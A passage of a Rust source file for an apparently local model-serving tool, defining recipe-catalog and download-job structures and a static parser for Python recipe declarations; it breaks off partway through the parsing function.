//! Ignition recipe catalog (`local-inference-lab/hyperflare-recipes` + community forks),
//! local `/mnt/models` revision/`CONFIG_SHA256` detection, `hf download` runner, and safe
//! model directory deletion.
//!
//! All recipe files are parsed statically in Rust — untrusted Python code from third-party
//! forks is never executed.

use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::ffi::CString;
use std::fs;
use std::io::Read;
use std::os::unix::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use tokio::process::Command;
use tokio::sync::{Semaphore, broadcast, watch};

use crate::api::App;
use crate::config::{CatalogConfig, RecipeSourceConfig};
use crate::metrics::Store;

const FETCH_TIMEOUT: Duration = Duration::from_secs(12);
const MAX_DOWNLOAD_LOG_LINES: usize = 500;
const MAX_HISTORY: usize = 10;
const SIDECAR_FILE: &str = ".chaldea-source.json";

use crate::util::now_millis;

// ---- Data structures ---------------------------------------------------------------------------

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq, Eq)]
pub struct DraftCheckpoint {
    pub name: String,
    pub repository: String,
    pub revision: String,
    pub hf_command: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, PartialEq, Eq)]
pub struct RawRecipeEntry {
    pub recipe: String,
    pub alias: String,
    pub served_model_name: String,
    pub repository: String,
    pub revision: String,
    pub architecture: Option<String>,
    pub context: Option<u64>,
    pub stored_bytes: Option<u64>,
    pub device_bytes: Option<u64>,
    pub tp_sizes: Vec<u32>,
    pub has_engram: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub modality: Option<String>,
    pub config_sha256: Option<String>,
    pub draft_repos: Vec<(String, String, String)>,
}

#[derive(Clone, Debug, Serialize)]
pub struct SourceStatus {
    pub name: String,
    pub repo: Option<String>,
    pub branch: String,
    pub local_path: Option<PathBuf>,
    pub ok: bool,
    pub recipe_count: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

#[derive(Clone, Debug, Serialize)]
pub struct RecipeCatalogItem {
    pub recipe: String,
    pub alias: String,
    pub served_model_name: String,
    pub repository: String,
    pub revision: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub architecture: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub context: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub stored_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub device_bytes: Option<u64>,
    pub tp_sizes: Vec<u32>,
    pub has_engram: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub modality: Option<String>,
    /// Ready-to-run `ignition-diffusion export` command for diffusion/omni recipes.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub export_command: Option<String>,
    /// Origin badge: `"main"`, `"fork_new"`, or `"fork_override"`.
    pub source_kind: &'static str,
    pub source_name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub overrides_repository: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub overrides_revision: Option<String>,
    pub local_only: bool,
    pub dir_name: String,
    pub target_dir: PathBuf,
    pub hf_command: String,
    pub draft_checkpoints: Vec<DraftCheckpoint>,
    /// `up_to_date`, `update_available`, `present_unverified`, `not_downloaded`, or `local_only`.
    pub local_status: &'static str,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub installed_revision: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub local_bytes: Option<u64>,
}

#[derive(Clone, Debug, Serialize)]
pub struct LocalModelDir {
    pub dir_name: String,
    pub path: PathBuf,
    pub bytes: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub repository: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub revision: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub source: Option<String>,
}

#[derive(Clone, Debug, Serialize)]
pub struct CatalogResponse {
    pub models_dir: PathBuf,
    pub disk_total_bytes: Option<u64>,
    pub disk_free_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub is_network_fs: Option<bool>,
    pub fetched_at: u64,
    pub sources: Vec<SourceStatus>,
    pub recipes: Vec<RecipeCatalogItem>,
    pub local_dirs: Vec<LocalModelDir>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
struct DownloadSidecar {
    repository: String,
    revision: String,
    #[serde(default)]
    source: Option<String>,
    downloaded_at: u64,
}

#[derive(Clone)]
struct CachedFetch {
    at: Instant,
    fetched_at: u64,
    sources: Vec<SourceStatus>,
    diffed: Vec<DiffedEntry>,
}

#[derive(Clone)]
struct DiffedEntry {
    entry: RawRecipeEntry,
    source_name: String,
    source_kind: &'static str,
    overrides_repository: Option<String>,
    overrides_revision: Option<String>,
}

#[derive(Clone, Debug, Serialize)]
pub struct CoreBranchVariant {
    pub revision: String,
    pub platform: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub tp_size: Option<u32>,
    pub archive: bool,
    pub target_commit: String,
    pub matches_cluster: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub compat_note: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub total_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub file_count: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub has_engram: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub has_publisher_json: Option<bool>,
    pub dir_name: String,
    pub flare_command: String,
    pub hf_command: String,
    pub local_status: &'static str,
    /// Cluster Spark nodes that currently hold a matching core in their local Orbit NVMe cache.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub cached_on_nodes: Vec<String>,
}

#[derive(Clone, Debug, Serialize)]
pub struct CoreRepoEntry {
    pub repository: String,
    pub source_name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub requested_revision: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub base_model: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub license: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub last_modified: Option<String>,
    pub likes: u64,
    pub gated: bool,
    pub tags: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub modality: Option<String>,
    pub platforms: Vec<String>,
    pub variants: Vec<CoreBranchVariant>,
}

#[derive(Clone, Debug, Serialize)]
pub struct CoreSourceStatus {
    pub name: String,
    pub org: Option<String>,
    pub repo: Option<String>,
    pub ok: bool,
    pub repo_count: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

#[derive(Clone, Debug, Serialize)]
pub struct CoreCatalogResponse {
    pub cluster_platform: Option<String>,
    pub cluster_gpus: usize,
    pub cores_dir: PathBuf,
    pub flare_core_cache: PathBuf,
    pub disk_total_bytes: Option<u64>,
    pub disk_free_bytes: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub is_network_fs: Option<bool>,
    pub fetched_at: u64,
    pub sources: Vec<CoreSourceStatus>,
    pub repos: Vec<CoreRepoEntry>,
    pub local_dirs: Vec<LocalModelDir>,
}

#[derive(Clone)]
struct CachedCoreCatalog {
    at: Instant,
    fetched_at: u64,
    sources: Vec<CoreSourceStatus>,
    repos: Vec<CoreRepoEntry>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DownloadState {
    Running,
    Succeeded,
    Failed,
    Cancelled,
}

impl DownloadState {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Running => "running",
            Self::Succeeded => "succeeded",
            Self::Failed => "failed",
            Self::Cancelled => "cancelled",
        }
    }
}

impl std::fmt::Display for DownloadState {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DownloadMode {
    Hf,
    Flare,
    OrbitPush,
    Relocate,
}

impl DownloadMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Hf => "hf",
            Self::Flare => "flare",
            Self::OrbitPush => "orbit_push",
            Self::Relocate => "relocate",
        }
    }
}

impl std::fmt::Display for DownloadMode {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DownloadTarget {
    Models,
    Cores,
    FlareCache,
    OrbitNodes,
}

impl DownloadTarget {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Models => "models",
            Self::Cores => "cores",
            Self::FlareCache => "flare_cache",
            Self::OrbitNodes => "orbit_nodes",
        }
    }
}

impl std::fmt::Display for DownloadTarget {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct DownloadJob {
    pub id: u64,
    pub state: DownloadState,
    /// Transfer backend: [`DownloadMode::Hf`] (`hf download --local-dir`),
    /// [`DownloadMode::Flare`] (`flare download --revision`), or
    /// [`DownloadMode::OrbitPush`] (`flare orbit push --to ...`).
    pub mode: DownloadMode,
    /// Storage destination tier ([`DownloadTarget::Models`], [`DownloadTarget::Cores`],
    /// [`DownloadTarget::FlareCache`], or [`DownloadTarget::OrbitNodes`]).
    pub target: DownloadTarget,
    pub repository: String,
    pub revision: String,
    pub dir_name: String,
    pub target_dir: PathBuf,
    /// Ordered target Spark nodes when `mode == DownloadMode::OrbitPush`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub target_nodes: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub roce_flag: Option<String>,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub roce_proxy: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub transfer_streams: Option<u8>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub source: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub warnings: Vec<String>,
    pub requested_by: String,
    pub started_at: u64,
    pub finished_at: Option<u64>,
    pub error: Option<String>,
    #[serde(default)]
    pub log: Vec<String>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct PersistedDownloads {
    #[serde(default)]
    next_id: u64,
    #[serde(default)]
    current: Option<DownloadJob>,
    #[serde(default)]
    history: Vec<DownloadJob>,
}

#[derive(Clone, Debug)]
pub enum DownloadEvent {
    Line { job: u64, line: String },
    State(Box<DownloadJob>),
}

#[derive(Default)]
struct DownloadInner {
    next_id: u64,
    current: Option<DownloadJob>,
    history: Vec<DownloadJob>,
    cancel_tx: Option<watch::Sender<Option<String>>>,
    lease: Option<crate::api::FleetLeaseGuard>,
}

pub struct CatalogState {
    cache: tokio::sync::Mutex<Option<CachedFetch>>,
    core_cache: tokio::sync::Mutex<Option<CachedCoreCatalog>>,
    downloads: Mutex<DownloadInner>,
    events: broadcast::Sender<DownloadEvent>,
    persist_path: Option<PathBuf>,
    persist_lock: Mutex<()>,
}

impl Default for CatalogState {
    fn default() -> Self {
        Self {
            cache: tokio::sync::Mutex::new(None),
            core_cache: tokio::sync::Mutex::new(None),
            downloads: Mutex::new(DownloadInner::default()),
            events: broadcast::channel(256).0,
            persist_path: None,
            persist_lock: Mutex::new(()),
        }
    }
}

#[derive(Debug)]
pub enum CatalogError {
    BadRequest(String),
    Conflict(String),
    NotFound(String),
    Internal(String),
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DownloadRequest {
    pub repository: String,
    pub revision: String,
    /// `"hf"` (default, downloads into `models_dir` / `cores_dir`) or `"flare"` (`flare download`
    /// locally, or `flare orbit push` directly to target Sparks when `nodes` is non-empty).
    #[serde(default)]
    pub mode: Option<String>,
    /// `"models"` (cold storage / Ignition) or `"cores"` (local NVMe) when `mode == "hf"`.
    /// Omitted auto-routes `*-FLARE` repos / hardware branches to `"cores"`.
    #[serde(default)]
    pub target: Option<String>,
    /// Optional target Spark nodes (e.g. `["spark-2", "spark-3"]`) when `mode == "flare"`.
    /// Stages directly into those nodes' local NVMe caches over CX-7 via `flare orbit push`.
    #[serde(default)]
    pub nodes: Vec<String>,
    /// Optional RoCE fabric mode (`"auto"`, `"direct"`, `"ring"`, `"chain"`) when staging to `nodes`.
    #[serde(default)]
    pub roce_topology: Option<String>,
    /// Enable `--roce-proxy` (CPU relay) alongside `--roce-ring` / `--roce-chain`.
    #[serde(default)]
    pub roce_proxy: Option<bool>,
    /// Optional parallel fabric transfer streams (`1..=64`) when staging to `nodes`.
    #[serde(default)]
    pub transfer_streams: Option<u8>,
    #[serde(default)]
    pub dir_name: Option<String>,
    #[serde(default)]
    pub source: Option<String>,
    #[serde(default)]
    pub expected_bytes: Option<u64>,
    #[serde(default)]
    pub force: bool,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CorePushRequest {
    /// HF repo (`ORG/MODEL[@REV]`), controller-local/NFS core path (`/mnt/models/.../model.safetensors`),
    /// or `NODE:/absolute/path`.
    pub core: String,
    /// Ordered target Spark nodes (e.g. `["spark-2", "spark-3"]`; node 0 gets the complete core,
    /// peers get sparse rank slices over CX-7 when count matches TP).
    pub nodes: Vec<String>,
    /// Optional HF branch/revision (`--revision REV`) when `core` is a Hugging Face repository.
    #[serde(default)]
    pub revision: Option<String>,
    /// Fabric mode: `"auto"` (default, uses `[topology]`), `"direct"`, `"ring"`, or `"chain"`.
    #[serde(default)]
    pub roce_topology: Option<String>,
    /// Enable `--roce-proxy` (CPU relay) alongside `--roce-ring` / `--roce-chain`.
    #[serde(default)]
    pub roce_proxy: Option<bool>,
    /// Optional parallel TCP transfer streams per file over CX-7 (`1..=64`, Flare default 8).
    #[serde(default)]
    pub transfer_streams: Option<u8>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
pub struct DeleteModelRequest {
    pub dir_name: String,
    /// `"models"` (default, deletes inside `catalog.models_dir`) or `"cores"` (`catalog.cores_dir`).
    #[serde(default)]
    pub target: Option<String>,
    /// Explicit confirmation required before deleting files (not required when `dry_run: true`).
    #[serde(default)]
    pub confirm: bool,
    /// When true, validate all safety/running-group checks and return an exact preview of what
    /// would be deleted without acquiring the fleet lease, mutating disk, or auditing.
    #[serde(default)]
    pub dry_run: bool,
}

// ---- Safe static Python recipe parser ----------------------------------------------------------

/// Strip Python `# ...` comments outside string literals, preserving full UTF-8 characters.
fn strip_python_comments(src: &str) -> String {
    let mut out = String::with_capacity(src.len());
    let mut chars = src.char_indices().peekable();
    let mut in_quote: Option<char> = None;
    let mut triple = false;
    while let Some((idx, ch)) = chars.next() {
        if let Some(q) = in_quote {
            out.push(ch);
            if ch == '\\' && !triple {
                if let Some((_, esc)) = chars.next() {
                    out.push(esc);
                }
                continue;
            }
            if triple {
                if ch == q && src[idx..].starts_with(if q == '"' { "\"\"\"" } else { "'''" }) {
                    if let Some((_, c2)) = chars.next() {
                        out.push(c2);
                    }
                    if let Some((_, c3)) = chars.next() {
                        out.push(c3);
                    }
                    in_quote = None;
                    triple = false;
                }
            } else if ch == q {
                in_quote = None;
            }
            continue;
        }
        if ch == '#' {
            for (_, c) in chars.by_ref() {
                if c == '\n' {
                    out.push('\n');
                    break;
                }
            }
            continue;
        }
        if ch == '"' || ch == '\'' {
            let tri = if ch == '"' { "\"\"\"" } else { "'''" };
            if src[idx..].starts_with(tri) {
                in_quote = Some(ch);
                triple = true;
                out.push(ch);
                if let Some((_, c2)) = chars.next() {
                    out.push(c2);
                }
                if let Some((_, c3)) = chars.next() {
                    out.push(c3);
                }
                continue;
            }
            in_quote = Some(ch);
            triple = false;
        }
        out.push(ch);
    }
    out
}

fn unquote_python_str(raw: &str) -> Option<String> {
    let t = raw.trim();
    let t = t
        .strip_prefix("f\"")
        .or_else(|| t.strip_prefix("r\""))
        .map(|s| format!("\"{s}"))
        .unwrap_or_else(|| t.to_owned());
    let s = t.as_str();
    if (s.starts_with('"') && s.ends_with('"') && s.len() >= 2)
        || (s.starts_with('\'') && s.ends_with('\'') && s.len() >= 2)
    {
        return Some(s[1..s.len() - 1].to_owned());
    }
    None
}

/// Evaluate simple positive Python integer expressions (`177_421_592_008`, `16 << 30`,
/// `1_000 + 16 * 357_052_416`, constant references).
pub fn eval_py_int(expr: &str, int_consts: &HashMap<String, u64>) -> Option<u64> {
    let cleaned = expr.trim();
    if cleaned.is_empty() {
        return None;
    }
    // Strip wrapping parens.
    if cleaned.starts_with('(') && cleaned.ends_with(')') {
        let mut depth = 0i32;
        let mut wraps_all = true;
        for (idx, ch) in cleaned.char_indices() {
            match ch {
                '(' => depth += 1,
                ')' => {
                    depth -= 1;
                    if depth == 0 && idx + 1 < cleaned.len() {
                        wraps_all = false;
                        break;
                    }
                }
                _ => {}
            }
        }
        if wraps_all {
            return eval_py_int(&cleaned[1..cleaned.len() - 1], int_consts);
        }
    }
    // Python precedence: shift (`<<`) is lower than add/sub (`+`/`-`), which is lower than `*`/`//`.
    if let Some((pos, _)) = find_top_level_op(cleaned, &["<<"]) {
        let lhs = eval_py_int(&cleaned[..pos], int_consts)?;
        let rhs = eval_py_int(&cleaned[pos + 2..], int_consts)?;
        let shift = u32::try_from(rhs).ok()?;
        return lhs.checked_shl(shift);
    }
    if let Some((pos, op)) = find_top_level_op(cleaned, &["+", "-"]) {
        let lhs = eval_py_int(&cleaned[..pos], int_consts)?;
        let rhs = eval_py_int(&cleaned[pos + 1..], int_consts)?;
        return if op == "+" {
            lhs.checked_add(rhs)
        } else {
            lhs.checked_sub(rhs)
        };
    }
    // Multiply / floor-div: '*' / '//'
    if let Some((pos, op)) = find_top_level_op(cleaned, &["//", "*"]) {
        let lhs = eval_py_int(&cleaned[..pos], int_consts)?;
        let rhs = eval_py_int(&cleaned[pos + op.len()..], int_consts)?;
        return if op == "*" {
            lhs.checked_mul(rhs)
        } else {
            (rhs > 0).then(|| lhs / rhs)
        };
    }
    let no_us: String = cleaned.chars().filter(|&c| c != '_').collect();
    if let Ok(v) = no_us.parse::<u64>() {
        return Some(v);
    }
    if let Some(&v) = int_consts.get(cleaned) {
        return Some(v);
    }
    // Also handle `OBJ.attr` where `attr` is known (e.g. `QWEN4_35B_GEOMETRY.max_position_embeddings`).
    if let Some((_, attr)) = cleaned.rsplit_once('.')
        && let Some(&v) = int_consts.get(attr)
    {
        return Some(v);
    }
    None
}

fn find_top_level_op<'a>(s: &str, ops: &[&'a str]) -> Option<(usize, &'a str)> {
    let bytes = s.as_bytes();
    let mut depth = 0i32;
    let mut found = None;
    let mut skip_until = 0usize;
    for (i, ch) in s.char_indices() {
        if i < skip_until {
            continue;
        }
        match ch {
            '(' | '[' | '{' => depth += 1,
            ')' | ']' | '}' => depth -= 1,
            _ if depth == 0 => {
                for &op in ops {
                    if s[i..].starts_with(op) && i > 0 {
                        // Avoid splitting `<-` and skip unary signs.
                        if op == "-" && bytes[i - 1] == b'<' {
                            continue;
                        }
                        found = Some((i, op));
                        skip_until = i + op.len();
                        break;
                    }
                }
            }
            _ => {}
        }
    }
    found
}

/// Extract balanced call argument body for every occurrence of `<ident>(` in `src`.
fn find_calls<'a>(src: &'a str, ident: &str) -> Vec<&'a str> {
    let mut results = Vec::new();
    let bytes = src.as_bytes();
    let needle = format!("{ident}(");
    let mut pos = 0;
    while let Some(rel) = src[pos..].find(&needle) {
        let start = pos + rel;
        let prev_ok =
            start == 0 || !(bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_');
        let open = start + ident.len();
        if prev_ok && let Some(close) = find_matching_paren(src, open) {
            results.push(&src[open + 1..close]);
            pos = close + 1;
            continue;
        }
        pos = start + needle.len();
    }
    results
}

fn find_matching_paren(src: &str, open: usize) -> Option<usize> {
    let bytes = src.as_bytes();
    let open_ch = *bytes.get(open)?;
    let close_ch = match open_ch {
        b'(' => b')',
        b'[' => b']',
        b'{' => b'}',
        _ => return None,
    };
    let mut depth = 0i32;
    let mut in_quote: Option<u8> = None;
    let mut i = open;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'"' || b == b'\'' {
            in_quote = Some(b);
        } else if b == open_ch {
            depth += 1;
        } else if b == close_ch {
            depth -= 1;
            if depth == 0 {
                return Some(i);
            }
        }
        i += 1;
    }
    None
}

/// Split top-level `key=value` keyword arguments inside a Python call body.
fn parse_kwargs(body: &str) -> BTreeMap<String, String> {
    let mut map = BTreeMap::new();
    let bytes = body.as_bytes();
    let mut depth = 0i32;
    let mut in_quote: Option<u8> = None;
    let mut start = 0usize;
    let mut parts = Vec::new();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => in_quote = Some(b),
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            b',' if depth == 0 => {
                parts.push(&body[start..i]);
                start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }
    if start < body.len() {
        parts.push(&body[start..]);
    }
    for part in parts {
        let trimmed = part.trim();
        if let Some((k, v)) = split_top_level_eq(trimmed) {
            let key = k.trim();
            if !key.is_empty() && key.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                map.insert(key.to_owned(), v.trim().to_owned());
            }
        }
    }
    map
}

fn split_top_level_eq(s: &str) -> Option<(&str, &str)> {
    let bytes = s.as_bytes();
    let mut depth = 0i32;
    let mut in_quote: Option<u8> = None;
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => in_quote = Some(b),
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            b'=' if depth == 0 => {
                let next_eq = bytes.get(i + 1) == Some(&b'=');
                let prev_op = i > 0 && matches!(bytes[i - 1], b'!' | b'<' | b'>' | b'=');
                if !next_eq && !prev_op {
                    return Some((&s[..i], &s[i + 1..]));
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

/// Extract supported TP sizes from `ranks=MappingProxyType({...})` or `ranks={1: ..., 2: ...}`
/// or comprehension `{world: ... for world in (2, 3, 4, 6)}`.
fn parse_tp_sizes(expr: &str) -> Vec<u32> {
    let mut set = BTreeSet::new();
    let Some(brace) = expr.find('{') else {
        return Vec::new();
    };
    let Some(end) = find_matching_paren(expr, brace) else {
        return Vec::new();
    };
    let inner = &expr[brace + 1..end];

    // Pattern 1: comprehension `for <var> in (2, 3, 4, 6)` or `[2, 4]`
    if let Some(idx) = inner.find(" in ") {
        let rest = inner[idx + 4..].trim();
        if let Some(open) = rest.find(['(', '['])
            && let Some(close) = find_matching_paren(rest, open)
        {
            for tok in rest[open + 1..close].split(',') {
                if let Ok(n) = tok.trim().parse::<u32>()
                    && n > 0
                    && n <= 64
                {
                    set.insert(n);
                }
            }
            if !set.is_empty() {
                return set.into_iter().collect();
            }
        }
    }

    // Pattern 2: explicit dict keys `1: ..., 2: ..., 4: ...` at depth 0 inside `{ ... }`
    let bytes = inner.as_bytes();
    let mut depth = 0i32;
    let mut in_quote: Option<u8> = None;
    let mut start = 0usize;
    let mut i = 0;
    let mut entries = Vec::new();
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => in_quote = Some(b),
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            b',' if depth == 0 => {
                entries.push(&inner[start..i]);
                start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }
    if start < inner.len() {
        entries.push(&inner[start..]);
    }
    for entry in entries {
        if let Some((k, _)) = entry.split_once(':')
            && let Ok(n) = k.trim().parse::<u32>()
            && n > 0
            && n <= 64
        {
            set.insert(n);
        }
    }
    set.into_iter().collect()
}

fn collect_module_constants(
    files: &BTreeMap<String, String>,
) -> (HashMap<String, String>, HashMap<String, u64>) {
    let mut str_consts: HashMap<String, String> = HashMap::new();
    let mut int_consts: HashMap<String, u64> = HashMap::new();
    for text in files.values() {
        let clean = strip_python_comments(text);
        for line in clean.lines() {
            let trimmed = line.trim();
            // Capture top-level `CONST = ...` and dict entries `"max_position_embeddings": 262144`
            if let Some((lhs, rhs)) = split_top_level_eq(trimmed) {
                let ident = lhs.trim().split(':').next().unwrap_or("").trim();
                if !ident.is_empty()
                    && ident
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'_')
                {
                    if let Some(s) = unquote_python_str(rhs) {
                        str_consts.insert(ident.to_owned(), s);
                    } else if let Some(v) = eval_py_int(rhs, &int_consts) {
                        int_consts.insert(ident.to_owned(), v);
                    }
                }
            }
            if let Some(rest) = trimmed.strip_prefix("\"max_position_embeddings\"")
                && let Some((_, val)) = rest.split_once(':')
                && let Some(v) = eval_py_int(val.trim_end_matches(','), &int_consts)
            {
                int_consts.insert("max_position_embeddings".to_owned(), v);
            }
        }
    }
    (str_consts, int_consts)
}

fn resolve_str(raw: &str, str_consts: &HashMap<String, String>) -> Option<String> {
    if let Some(s) = unquote_python_str(raw) {
        return Some(s);
    }
    let t = raw.trim();
    if let Some(v) = str_consts.get(t) {
        return Some(v.clone());
    }
    if let Some((_, attr)) = t.rsplit_once('.')
        && let Some(v) = str_consts.get(attr)
    {
        return Some(v.clone());
    }
    None
}

/// Statically parse all `Recipe(...)` and `Checkpoint(...)` declarations from one recipe folder's
/// `.py` files (filename -> text).
pub fn parse_recipe_folder(files: &BTreeMap<String, String>) -> Vec<RawRecipeEntry> {
    let Some(recipe_src) = files.get("recipe.py") else {
        return Vec::new();
    };
    let (str_consts, int_consts) = collect_module_constants(files);

    // Detect Engram / PLE usage across recipe files.
    let has_engram = files.values().any(|t| {
        let lower = t.to_ascii_lowercase();
        lower.contains("engram") || lower.contains("ple_embedding") || lower.contains("ple_prefix")
    });

    // Discover companion draft repos like `DFLY2_REPOSITORY` / `DFLY2_REVISION`.
    let mut draft_repos: Vec<(String, String, String)> = Vec::new();
    for (k, repo) in &str_consts {
        if let Some(prefix) = k.strip_suffix("_REPOSITORY") {
            let rev_key = format!("{prefix}_REVISION");
            if let Some(rev) = str_consts.get(&rev_key)
                && repo.contains('/')
            {
                draft_repos.push((prefix.to_ascii_lowercase(), repo.clone(), rev.clone()));
            }
        }
    }
    draft_repos.sort();

    // Detect diffusion / omni recipes from `hyperflare_diffusion_recipes` helpers & `page_tokens`.
    let uses_diffusion_params = files.values().any(|t| {
        t.contains("DiffusionResolutionsParameters") || t.contains("hyperflare_diffusion_recipes")
    });

    let clean_recipe = strip_python_comments(recipe_src);
    let mut out = Vec::new();
    for recipe_body in find_calls(&clean_recipe, "Recipe") {
        let rkw = parse_kwargs(recipe_body);
        let Some(recipe_name) = rkw.get("name").and_then(|v| resolve_str(v, &str_consts)) else {
            continue;
        };
        let default_served = rkw
            .get("served_model_name")
            .and_then(|v| resolve_str(v, &str_consts))
            .unwrap_or_else(|| recipe_name.clone());
        let context = rkw.get("context").and_then(|v| eval_py_int(v, &int_consts));
        let page_tokens = rkw
            .get("page_tokens")
            .and_then(|v| eval_py_int(v, &int_consts));
        let recipe_modality = if page_tokens == Some(0) {
            Some("diffusion".to_owned())
        } else if uses_diffusion_params {
            Some("omni".to_owned())
        } else {
            None
        };
        let recipe_tp = rkw
            .get("ranks")
            .map(|v| parse_tp_sizes(v))
            .unwrap_or_default();
        let Some(ckpts_expr) = rkw.get("checkpoints") else {
            continue;
        };

        for ckpt_body in find_calls(ckpts_expr, "Checkpoint") {
            let ckw = parse_kwargs(ckpt_body);
            let Some(alias) = ckw.get("alias").and_then(|v| resolve_str(v, &str_consts)) else {
                continue;
            };
            let Some(repository) = ckw
                .get("repository")
                .and_then(|v| resolve_str(v, &str_consts))
            else {
                continue;
            };
            let revision = ckw
                .get("revision")
                .and_then(|v| resolve_str(v, &str_consts))
                .unwrap_or_else(|| "main".to_owned());
            let served_model_name = ckw
                .get("served_model_name")
                .and_then(|v| resolve_str(v, &str_consts))
                .unwrap_or_else(|| default_served.clone());
            let architecture = ckw
                .get("architecture")
                .and_then(|v| resolve_str(v, &str_consts));
            let stored_bytes = ckw
                .get("stored_bytes")
                .and_then(|v| eval_py_int(v, &int_consts));
            let device_bytes = ckw
                .get("device_bytes")
                .and_then(|v| eval_py_int(v, &int_consts));
            let tp_sizes = ckw
                .get("ranks")
                .map(|v| parse_tp_sizes(v))
                .filter(|v| !v.is_empty())
                .unwrap_or_else(|| recipe_tp.clone());

            // Match `CONFIG_SHA256` when this checkpoint matches `MODEL_ID` (or is the sole checkpoint).
            let matches_schema_model = str_consts.get("MODEL_ID").is_none_or(|m| m == &repository);
            let config_sha256 = if matches_schema_model {
                str_consts.get("CONFIG_SHA256").cloned()
            } else {
                None
            };

            out.push(RawRecipeEntry {
                recipe: recipe_name.clone(),
                alias,
                served_model_name,
                repository,
                revision,
                architecture,
                context,
                stored_bytes,
                device_bytes,
                tp_sizes,
                has_engram,
